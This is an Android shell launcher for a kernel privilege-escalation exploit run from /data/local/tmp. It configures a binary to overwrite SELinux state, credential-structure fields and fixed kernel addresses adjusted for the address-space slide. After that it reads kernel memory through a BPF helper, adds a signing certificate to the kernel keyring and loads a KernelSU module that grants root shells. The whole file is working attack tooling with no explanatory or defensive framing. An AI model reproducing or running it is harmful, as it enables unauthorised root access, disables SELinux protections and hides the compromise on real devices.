#!/system/bin/sh
cd /data/local/tmp/cb1 || exit 1
CYC="${1:-50}"
: > probe151p.out; chmod 666 probe151p.out
: > h221.log; chmod 666 h221.log
: > h221_guard.log; chmod 666 h221_guard.log
chmod 777 /data/local/tmp/cb1 2>/dev/null
DYN="/data/local/tmp/cb1/dyn_h25_$$_$(date +%s).txt"
export DYN
chmod 777 /data/local/tmp/cb1 2>/dev/null
: > "$DYN"
chmod 666 "$DYN"
G4_PROFILE=/data/local/tmp/cb1/profile-peat00.json \
G4_LOG=/data/local/tmp/cb1/h221.log \
G4_GUARD_LOG=/data/local/tmp/cb1/h221_guard.log \
G4_TLATCH=1 G4_PIN=1 G4_ARM_GATE=1 G4_FAST_TRIGGER=1 G4_LK_OFF=0x40 G4_MCAST_STAMP=1 G4_NO_ADJ=1 G4_RBL=1 G4_TRIG_KIND=4 \
G4_ROUNDS='selinux_state,cred+0x24,cred+0x04,abs:0xffffff800af0000c+slide,abs:0xffffff800af00010+slide,cred+0x40=0xffffff800acffffe+slide,dyn:0x90=0xffffff800acffffe+slide,abs:0xffffff800b21599e+slide=0xffffff800ad00000+slide' \
G4_CAP21=1 \
G4_STAMP_LOOP=1 G4_FORK_GUARD=40 G4_FORK_GUARD_LEAK=800 G4_HITS_MIN=100 G4_HITS_MAX=6000 G4_GUARD_TRIES=2 \
G4_WINDOW=1 G4_DYN=1 G4_DYN_CLOSE=1 G4_DYNH_PATH=$DYN \
G4_GUARD_CMD='exec >> /data/local/tmp/cb1/probe151p.out 2>&1; echo "=== windowA"; grep ^Uid /proc/self/status; TXT=$(grep "^\[perf\].*runtime _text" /data/local/tmp/cb1/h221.log | tail -1 | sed "s/.*runtime _text=\(0x[0-9a-fA-F]*\).*/\1/"); echo "TXT=$TXT"; H=$(/data/local/tmp/cb1/bpfread_abs $TXT 0xffffff800b11dec0 | sed -n "s/^READ\[.*\]=\(0x[0-9a-fA-F]*\).*/\1/p" | tail -1); echo "H=$H"; echo "$H" > $DYN; sync; echo "=== windowA done"' \
G4_GUARD_CMD2='exec >> /data/local/tmp/cb1/probe151p.out 2>&1; echo "=== windowB"; grep ^Uid /proc/self/status; cat /proc/sys/kernel/random/boot_id; /data/local/tmp/cb1/keyadd auto ksucert /data/local/tmp/cb1/test_cert.der; echo "ka=$?"; sync; insmod /data/local/tmp/cb1/kernelsu21v-peat00-signed.ko allow_shell=1 2>&1; echo "ir=$?"; sync; cat /proc/modules | grep kernelsu; echo "mg=$?"; sync; echo "=== dmesg"; dmesg | grep -E "ksu414: |permissive_map|fallback|allow root|mount_hide|reboot kprobe" | tail -15; echo "=== all done"' \
setsid ./g4k249_peat00 > /data/local/tmp/cb1/kp221.log 2>&1 < /dev/null &
echo launched $?
